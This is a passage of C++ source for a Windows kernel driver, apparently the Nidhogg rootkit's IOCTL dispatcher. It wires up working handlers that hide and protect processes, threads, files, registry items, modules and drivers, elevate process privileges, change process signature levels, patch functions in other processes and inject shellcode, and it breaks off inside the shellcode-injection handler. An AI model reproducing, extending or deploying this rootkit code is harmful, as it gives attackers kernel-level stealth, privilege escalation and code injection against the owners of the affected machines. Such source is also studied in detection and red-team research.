#include "pch.h"
#include "IrpHandlers.h"
#ifdef NIDHOGG_SCRIPT_ENABLED
#include "ScriptEngine.h"
#endif

/*
* Description: GetRequestStringLength bounds and probes a nested request string.
* Parameters: @source -- String pointer; @limit -- Maximum characters including the terminator;
* @mode -- Pointer provenance; @length -- Result excluding the terminator.
* Returns: NTSTATUS indicating whether a terminated string was found.
*/
template<typename Char>
static NTSTATUS GetRequestStringLength(const Char* source, SIZE_T limit,
	KPROCESSOR_MODE mode, SIZE_T* length) {
	if (!source || !length || !limit)
		return STATUS_INVALID_PARAMETER;
	*length = 0;
	for (SIZE_T i = 0; i < limit; ++i) {
		if (mode == UserMode) {
			PVOID address = const_cast<Char*>(source + i);
			NTSTATUS status = ProbeAddress(address, sizeof(Char), alignof(Char));
			if (!NT_SUCCESS(status))
				return status;
		}
		__try {
			if (!source[i]) {
				*length = i;
				return STATUS_SUCCESS;
			}
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			return GetExceptionCode();
		}
	}
	return STATUS_INVALID_PARAMETER;
}

/*
* Description:
* NidhoggDeviceControl is responsible for handling IOCTLs and returning output to the user via IRPs.
* IOCTL callers share command validation and execution with the filter port dispatcher.
*
* Parameters:
* @DeviceObject [_Inout_ PDEVICE_OBJECT] -- Driver device used by script execution.
* @Irp			[_Inout_ PIRP]			 -- The IRP that contains the user data such as SystemBuffer, Irp stack, etc.
*
* Returns:
* @status		[NTSTATUS]			  -- Whether the function succeeded or not, if not the error code.
*/
_Function_class_(DRIVER_DISPATCH)
_IRQL_requires_max_(DISPATCH_LEVEL)
_IRQL_requires_same_
NTSTATUS NidhoggDeviceControl(_Inout_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp) {
	PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
	ULONG inputSize = stack->Parameters.DeviceIoControl.InputBufferLength;
	ULONG outputSize = stack->Parameters.DeviceIoControl.OutputBufferLength;
	SIZE_T information = 0;
	NTSTATUS status = NidhoggDispatchCommand(DeviceObject, stack->Parameters.DeviceIoControl.IoControlCode,
		Irp->AssociatedIrp.SystemBuffer, inputSize, outputSize,
		inputSize > outputSize ? inputSize : outputSize, UserMode, &information);
	Irp->IoStatus.Status = status;
	Irp->IoStatus.Information = information;
	IoCompleteRequest(Irp, IO_NO_INCREMENT);
	return status;
}

/*
* Description:
* NidhoggDispatchCommand validates and executes a command shared by IOCTL and port callers.
* Requests above PASSIVE_LEVEL fail before executing pageable or blocking operations.
*
* Parameters:
* @deviceObject -- Driver device used by script execution.
* @code -- Existing command identifier.
* @buffer -- Captured request and response storage.
* @inputSize -- Logical input size.
* @outputSize -- Logical output size.
* @capacity -- Allocated buffer capacity.
* @outputMode -- Provenance of nested output buffers.
* @information -- Receives the number of result bytes.
*
* Returns:
* @status [NTSTATUS] -- Command execution status.
*/
NTSTATUS NidhoggDispatchCommand(PDEVICE_OBJECT deviceObject, ULONG code, PVOID buffer, ULONG inputSize,
	ULONG outputSize, ULONG capacity, KPROCESSOR_MODE outputMode, SIZE_T* information) {
	NTSTATUS status = STATUS_SUCCESS;
	SIZE_T len = 0;
	if (!information)
		return STATUS_INVALID_PARAMETER;
	*information = 0;
	if (KeGetCurrentIrql() != PASSIVE_LEVEL)
		return STATUS_INVALID_DEVICE_STATE;
	if (inputSize > capacity || outputSize > capacity || (!buffer && capacity))
		return STATUS_INVALID_BUFFER_SIZE;
	IrqlGuard guard(PASSIVE_LEVEL);

	switch (code) {
	case IOCTL_PROTECT_UNPROTECT_PROCESS:
	{
		if (!Features.ProcessProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, process protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		if (inputSize != sizeof(IoctlProcessEntry)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlProcessEntry*>(buffer);

		if (!IsValidPid(data->Pid)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Protect) {
			if (!NidhoggProcessHandler->ProtectProcess(data->Pid)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to protect process with pid %d.\n", data->Pid);
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Protected process with pid %d.\n", data->Pid);
		}
		else {
			if (!NidhoggProcessHandler->RemoveProcess(data->Pid, ProcessType::Protected)) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Did not find process with pid %d in protected list.\n", data->Pid);
				status = STATUS_NOT_FOUND;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Unprotecting process with pid %d.\n", data->Pid);
		}
		len += inputSize;
		break;
	}

	case IOCTL_CLEAR_PROCESSES:
	{
		if (!Features.ProcessProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, process protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(ProcessType)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<ProcessType*>(buffer);

		switch (*data) {
			case ProcessType::Protected:
			case ProcessType::Hidden:
			case ProcessType::All: {
				NidhoggProcessHandler->ClearProcessList(*data);
				NidhoggLogger.Info(DRIVER_PREFIX "Cleared process list of type %d.\n", *data);
				break;
			}
			default: {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		break;
	}

	case IOCTL_HIDE_UNHIDE_PROCESS:
	{
		if (inputSize != sizeof(IoctlProcessEntry)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlProcessEntry*>(buffer);

		if (!IsValidPid(data->Pid)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Protect) {
			status = NidhoggProcessHandler->HideProcess(data->Pid);

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to hide process with pid %d: (0x%08X).\n", data->Pid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Hid process with pid %d.\n", data->Pid);
		}
		else {
			status = NidhoggProcessHandler->UnhideProcess(data->Pid);

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to unhide process with pid %d: (0x%08X).\n", data->Pid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Revealed process with pid %d.\n", data->Pid);
		}

		len += inputSize;
		break;
	}

	case IOCTL_ELEVATE_PROCESS:
	{
		if (inputSize != sizeof(ULONG)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<ULONG*>(buffer);

		if (!IsValidPid(*data)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		status = NidhoggProcessHandler->ElevateProcess(*data);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to elevate process with pid %d: (0x%08X).\n", *data, status);
			break;
		}
		NidhoggLogger.Info(DRIVER_PREFIX "Elevated process with pid %d.\n", *data);

		len += inputSize;
		break;
	}

	case IOCTL_SET_PROCESS_SIGNATURE_LEVEL:
	{
		if (inputSize != sizeof(IoctlProcessSignature)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlProcessSignature*>(buffer);

		if (!IsValidPid(data->Pid) ||
			(data->SignatureSigner < PsProtectedSignerNone || data->SignatureSigner > PsProtectedSignerMax) ||
			(data->SignerType < PsProtectedTypeNone || data->SignerType > PsProtectedTypeProtected)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		status = NidhoggProcessHandler->SetProcessSignature(data);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to set new signature to process with pid %d: (0x%08X).\n", data->Pid, status);
			break;
		}
		NidhoggLogger.Info(DRIVER_PREFIX "New signature applied to %d.\n", data->Pid);
		len += inputSize;
		break;
	}

	case IOCTL_LIST_PROCESSES:
	{
		if (outputSize != sizeof(IoctlProcessList)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlProcessList*>(buffer);

		switch (data->Type) {
			case ProcessType::Protected: {
				if (!Features.ProcessProtection) {
					NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, process protection feature is unavaliable.\n");
					status = STATUS_UNSUCCESSFUL;
					break;
				}
				status = NidhoggProcessHandler->ListProtectedProcesses(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
				break;
			}
			case ProcessType::Hidden: {
				status = NidhoggProcessHandler->ListHiddenProcesses(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
				break;
			}
			default: {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list processes of type %d: (0x%08X).\n", data->Type, status);
			break;
		}

		len += outputSize;
		break;
	}

	case IOCTL_PROTECT_UNPROTECT_THREAD:
	{
		if (!Features.ThreadProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, thread protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(IoctlThreadEntry)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlThreadEntry*>(buffer);

		if (data->Tid == 0) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Protect) {
			status = NidhoggThreadHandler->ProtectThread(data->Tid) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to protect thread with tid %d: (0x%08X)\n", data->Tid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Protecting thread with tid %d\n", data->Tid);
		}
		else {
			status = NidhoggThreadHandler->RemoveThread(data->Tid, ThreadType::Protected) ?
				STATUS_SUCCESS : STATUS_NOT_FOUND;

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to unprotect thread with tid %d: (0x%08X)\n", data->Tid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Unprotected thread with tid %d\n", data->Tid);
		}

		len += inputSize;
		break;
	}

	case IOCTL_HIDE_UNHIDE_THREAD:
	{
		if (inputSize != sizeof(IoctlThreadEntry)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlThreadEntry*>(buffer);

		if (data->Tid == 0) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Protect) {
			status = NidhoggThreadHandler->HideThread(data->Tid);

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to hide thread with tid %d: (0x%08X)\n", data->Tid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Hiding thread with tid %d\n", data->Tid);
		}
		else {
			status = NidhoggThreadHandler->UnhideThread(data->Tid);

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to unhide thread with tid %d: (0x%08X)\n", data->Tid, status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Unhiding thread with tid %d\n", data->Tid);
		}

		len += inputSize;
		break;
	}

	case IOCTL_CLEAR_THREADS:
	{
		if (!Features.ThreadProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, thread protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		if (inputSize != sizeof(ThreadType)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<ThreadType*>(buffer);

		switch (*data) {
			case ThreadType::Protected:
			case ThreadType::Hidden:
			case ThreadType::All: {
				NidhoggThreadHandler->ClearThreadList(*data);
				len += inputSize;
				break;
			}
			default: {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		break;
	}

	case IOCTL_LIST_THREADS:
	{
		if (outputSize != sizeof(IoctlThreadList)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlThreadList*>(buffer);

		switch (data->Type) {
		case ThreadType::Protected: {
			if (!Features.ThreadProtection) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, process protection feature is unavaliable.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			status = NidhoggThreadHandler->ListProtectedThreads(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
			break;
		}
		case ThreadType::Hidden: {
			status = NidhoggThreadHandler->ListHiddenThreads(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
			break;
		}
		default: {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list threads of type %d: (0x%08X).\n", data->Type, status);
			break;
		}

		len += outputSize;
		break;
	}

	case IOCTL_PROTECT_UNPROTECT_FILE:
	{
		if (!Features.FileProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, file protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		
		if (inputSize != sizeof(IoctlFileItem)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlFileItem*>(buffer);
		if (!data || !data->FilePath) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		SIZE_T filePathLen = 0;
		status = GetRequestStringLength(data->FilePath, MAX_PATH, outputMode, &filePathLen);
		if (!NT_SUCCESS(status))
			break;

		if (filePathLen == 0 || filePathLen >= MAX_PATH) {
			NidhoggLogger.Warning(DRIVER_PREFIX "File path is too long.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		MemoryAllocator<WCHAR*> filePath(MAX_PATH * sizeof(WCHAR));
		status = filePath.CopyData(data->FilePath, (filePathLen + 1) * sizeof(WCHAR));

		if (!NT_SUCCESS(status))
			break;
		if (filePath.Get()[filePathLen] != L'\0') {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Protect) {
			if (!NidhoggFileHandler->ProtectFile(filePath.Get())) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to add file.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Protected file %ws.\n", filePath.Get());
		}
		else {
			if (!NidhoggFileHandler->RemoveFile(filePath.Get(), FileType::Protected)) {
				status = STATUS_NOT_FOUND;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Unprotected file %ws.\n", filePath.Get());
		}

		len += inputSize;
		break;
	}

	case IOCTL_CLEAR_PROTECTED_FILES:
	{
		if (!Features.FileProtection) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, file protection feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(FileType)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<FileType*>(buffer);

		switch (*data) {
			case FileType::Protected:
			case FileType::All: {
				NidhoggFileHandler->ClearFilesList(*data);
				len += inputSize;
				break;
			}
			default: {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		break;
	}

	case IOCTL_LIST_FILES:
	{
		if (outputSize != sizeof(IoctlFileList)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlFileList*>(buffer);

		switch (data->Type) {
		case FileType::Protected: {
			if (!Features.FileProtection) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, file protection feature is unavaliable.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			status = NidhoggFileHandler->ListProtectedFiles(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
			break;
		}
		default: {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list files of type %d: (0x%08X).\n", data->Type, status);
			break;
		}

		len += outputSize;
		break;
	}

	case IOCTL_PROTECT_HIDE_REGITEM:
	{
		IoctlRegItem regItem{};

		if (!Features.RegistryFeatures) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, registry features are unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(IoctlRegItem)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlRegItem*>(buffer);
		regItem.Type = data->Type;
		SIZE_T keyLen = wcsnlen_s(data->KeyPath, REG_KEY_LEN);
		if (keyLen == REG_KEY_LEN) { status = STATUS_INVALID_PARAMETER; break; }

		if (!NidhoggRegistryHandler->IsValidKey(data->KeyPath)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Key is invalid.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		errno_t err = wcsncpy_s(regItem.KeyPath, data->KeyPath, keyLen);

		if (err != 0) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to copy to buffer.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (regItem.Type == RegItemType::ProtectedValue || regItem.Type == RegItemType::HiddenValue) {
			SIZE_T valueLen = wcsnlen_s(data->ValueName, REG_VALUE_LEN);
			if (valueLen == REG_VALUE_LEN) { status = STATUS_INVALID_PARAMETER; break; }

			if (!NidhoggRegistryHandler->IsValidValue(data->ValueName)) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Value is invalid.\n");
				status = STATUS_INVALID_PARAMETER;
				break;
			}
			err = wcsncpy_s(regItem.ValueName, data->ValueName, valueLen);

			if (err != 0) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to copy to buffer.\n");
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		if (!NidhoggRegistryHandler->AddRegItem(regItem)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to add registry item\n");
			status = STATUS_ALREADY_REGISTERED;
			break;
		}
		NidhoggLogger.Info(DRIVER_PREFIX "Added new registry item of type %d.\n", regItem.Type);

		len += inputSize;
		break;
	}

	case IOCTL_UNPROTECT_UNHIDE_REGITEM:
	{
		IoctlRegItem regItem{};

		if (!Features.RegistryFeatures) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, registry features are unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(IoctlRegItem)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlRegItem*>(buffer);
		regItem.Type = data->Type;
		SIZE_T keyLen = wcsnlen_s(data->KeyPath, REG_KEY_LEN);
		if (keyLen == REG_KEY_LEN) { status = STATUS_INVALID_PARAMETER; break; }

		if (!NidhoggRegistryHandler->IsValidKey(data->KeyPath)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Key is invalid.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		errno_t err = wcsncpy_s(regItem.KeyPath, data->KeyPath, keyLen);

		if (err != 0) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to copy to buffer.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (regItem.Type == RegItemType::ProtectedValue || regItem.Type == RegItemType::HiddenValue) {
			SIZE_T valueLen = wcsnlen_s(data->ValueName, REG_VALUE_LEN);
			if (valueLen == REG_VALUE_LEN) { status = STATUS_INVALID_PARAMETER; break; }

			if (!NidhoggRegistryHandler->IsValidValue(data->ValueName)) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Value is invalid.\n");
				status = STATUS_INVALID_PARAMETER;
				break;
			}
			err = wcsncpy_s(regItem.ValueName, data->ValueName, valueLen);

			if (err != 0) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to copy to buffer.\n");
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		if (!NidhoggRegistryHandler->RemoveRegItem(regItem)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove registry item\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		NidhoggLogger.Info(DRIVER_PREFIX "Removed registry item of type %d.\n", regItem.Type);

		len += inputSize;
		break;
	}

	case IOCTL_CLEAR_REGITEMS:
	{
		if (!Features.RegistryFeatures) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, registry features are unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		
		if (inputSize != sizeof(RegItemType)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<RegItemType*>(buffer);

		switch (*data) {
			case RegItemType::HiddenKey:
			case RegItemType::ProtectedKey:
			case RegItemType::ProtectedValue:
			case RegItemType::HiddenValue: {
				NidhoggRegistryHandler->ClearRegistryList(*data);
				len += inputSize;
				break;
			}
			default: {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
		}
		break;
	}

	case IOCTL_LIST_REGITEMS:
	{
		if (!Features.RegistryFeatures) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, registry features are unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		
		if (outputSize != sizeof(IoctlRegistryList)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlRegistryList*>(buffer);
		status = NidhoggRegistryHandler->ListRegistryItems(data, outputMode) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;

		len += outputSize;
		break;
	}

	case IOCTL_PATCH_MODULE:
	{
		IoctlPatchedModule patchedModule{};

		if (!Features.FunctionPatching) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, function patching feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		
		if (inputSize != sizeof(IoctlPatchedModule)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlPatchedModule*>(buffer);
		patchedModule.Pid = data->Pid;
		patchedModule.PatchLength = data->PatchLength;
		SIZE_T functionLength = 0;
		status = GetRequestStringLength(data->FunctionName, MAX_PATH_COPY, outputMode, &functionLength);
		if (!NT_SUCCESS(status)) break;
		SIZE_T strSize = functionLength + 1;

		MemoryAllocator<CHAR*> functionName(strSize);
		status = functionName.CopyData(data->FunctionName, strSize);

		if (!NT_SUCCESS(status))
			break;
		if (functionName.Get()[functionLength] != '\0') { status = STATUS_INVALID_PARAMETER; break; }
		patchedModule.FunctionName = functionName.Get();

		SIZE_T moduleLength = 0;
		status = GetRequestStringLength(data->ModuleName, MAX_PATH_COPY, outputMode, &moduleLength);
		if (!NT_SUCCESS(status)) break;
		strSize = (moduleLength + 1) * sizeof(WCHAR);
		MemoryAllocator<WCHAR*> moduleName(strSize);
		status = moduleName.CopyData(data->ModuleName, strSize);

		if (!NT_SUCCESS(status))
			break;
		if (moduleName.Get()[moduleLength] != L'\0') { status = STATUS_INVALID_PARAMETER; break; }
		patchedModule.ModuleName = moduleName.Get();

		MemoryAllocator<PVOID> patch(data->PatchLength);
		status = patch.CopyData(data->Patch, data->PatchLength);

		if (!NT_SUCCESS(status))
			break;
		patchedModule.Patch = patch.Get();

		if (!IsValidPid(data->Pid)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid PID.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		status = NidhoggMemoryHandler->PatchModule(patchedModule);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to patch module %ws and function %s for process %d: (0x%08X).\n",
				patchedModule.ModuleName, patchedModule.FunctionName, patchedModule.Pid, status);
			break;
		}
		NidhoggLogger.Info(DRIVER_PREFIX "Patched module %ws and function %s for process %d.\n", patchedModule.ModuleName, patchedModule.FunctionName, patchedModule.Pid);
		len += inputSize;
		break;
	}

	case IOCTL_HIDE_RESTORE_MODULE:
	{
		IoctlHiddenModuleInfo hiddenModule{};

		if (!Features.ModuleHiding) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, hiding module feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(IoctlHiddenModuleInfo)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlHiddenModuleInfo*>(buffer);
		hiddenModule.Hide = data->Hide;
		hiddenModule.Pid = data->Pid;
		SIZE_T moduleNameLength = 0;
		status = GetRequestStringLength(data->ModuleName, MAX_PATH_COPY, outputMode, &moduleNameLength);
		if (!NT_SUCCESS(status)) break;
		SIZE_T moduleNameSize = (moduleNameLength + 1) * sizeof(WCHAR);

		MemoryAllocator<WCHAR*> moduleName(moduleNameSize);
		status = moduleName.CopyData(data->ModuleName, moduleNameSize);

		if (!NT_SUCCESS(status))
			break;
		if (moduleName.Get()[moduleNameLength] != L'\0') { status = STATUS_INVALID_PARAMETER; break; }
		hiddenModule.ModuleName = moduleName.Get();

		if (!IsValidPid(hiddenModule.Pid)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Buffer is invalid.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		status = hiddenModule.Hide ? NidhoggMemoryHandler->HideModule(hiddenModule) : 
			NidhoggMemoryHandler->RestoreModule(hiddenModule);

		if (!NT_SUCCESS(status)) {
			if (hiddenModule.Hide)
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to hide module %ws for process %d: (0x%08X).\n", hiddenModule.ModuleName,
					hiddenModule.Pid, status);
			else
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to restore module %ws for process %d: (0x%08X).\n", hiddenModule.ModuleName,
					hiddenModule.Pid, status);
			break;
		}
		if (hiddenModule.Hide)
			NidhoggLogger.Info(DRIVER_PREFIX "Hid module %ws for process %d.\n", hiddenModule.ModuleName, hiddenModule.Pid);
		else
			NidhoggLogger.Info(DRIVER_PREFIX "Restored module %ws for process %d.\n", hiddenModule.ModuleName, hiddenModule.Pid);

		len += inputSize;
		break;
	}

	case IOCTL_HIDE_UNHIDE_DRIVER:
	{
		if (inputSize != sizeof(IoctlHiddenDriverInfo)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Invalid buffer type.\n");
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlHiddenDriverInfo*>(buffer);
		SIZE_T driverNameLength = 0;
		status = GetRequestStringLength(data->DriverName, MAX_PATH_COPY, outputMode, &driverNameLength);
		if (!NT_SUCCESS(status)) break;
		SIZE_T driverNameSize = (driverNameLength + 1) * sizeof(WCHAR);

		MemoryAllocator<WCHAR*> driverName(driverNameSize);
		status = driverName.CopyData(data->DriverName, driverNameSize);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Buffer is invalid.\n");
			break;
		}
		if (driverName.Get()[driverNameLength] != L'\0') { status = STATUS_INVALID_PARAMETER; break; }

		if (data->Hide) {
			status = NidhoggMemoryHandler->HideDriver(driverName.Get());

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to hide driver %ws: (0x%08X)\n", driverName.Get(), status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Hid driver %ws.\n", driverName.Get());
		}
		else {
			status = NidhoggMemoryHandler->UnhideDriver(driverName.Get());

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to restore driver %ws: (0x%08X)\n", driverName.Get(), status);
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Restored driver %ws.\n", driverName.Get());
		}

		len += inputSize;
		break;
	}

	case IOCTL_INJECT_SHELLCODE:
	{
		IoctlShellcodeInfo shellcodeInfo{};
		
		if (inputSize != sizeof(IoctlShellcodeInfo)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlShellcodeInfo*>(buffer);
		shellcodeInfo.Pid = data->Pid;

		if (!IsValidPid(shellcodeInfo.Pid)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		shellcodeInfo.Type = data->Type;
		shellcodeInfo.ShellcodeSize = data->ShellcodeSize;
		shellcodeInfo.Parameter1 = NULL;
		shellcodeInfo.Parameter1Size = data->Parameter1Size;
		shellcodeInfo.Parameter2 = NULL;
		shellcodeInfo.Parameter2Size = data->Parameter2Size;
		shellcodeInfo.Parameter3 = NULL;
		shellcodeInfo.Parameter3Size = data->Parameter3Size;

		MemoryAllocator<PVOID> shellcode(shellcodeInfo.ShellcodeSize);
		status = shellcode.CopyData(data->Shellcode, shellcodeInfo.ShellcodeSize);

		if (!NT_SUCCESS(status))
			break;
		shellcodeInfo.Shellcode = shellcode.Get();

		// Copy parameters
		MemoryAllocator<PVOID> parameter1(shellcodeInfo.Parameter1Size);
		MemoryAllocator<PVOID> parameter2(shellcodeInfo.Parameter2Size);
		MemoryAllocator<PVOID> parameter3(shellcodeInfo.Parameter3Size);
		if (shellcodeInfo.Parameter1Size > 0) {
			status = parameter1.CopyData(data->Parameter1, shellcodeInfo.Parameter1Size);

			if (!NT_SUCCESS(status))
				break;
			shellcodeInfo.Parameter1 = parameter1.Get();
		}

		if (shellcodeInfo.Parameter2Size > 0) {
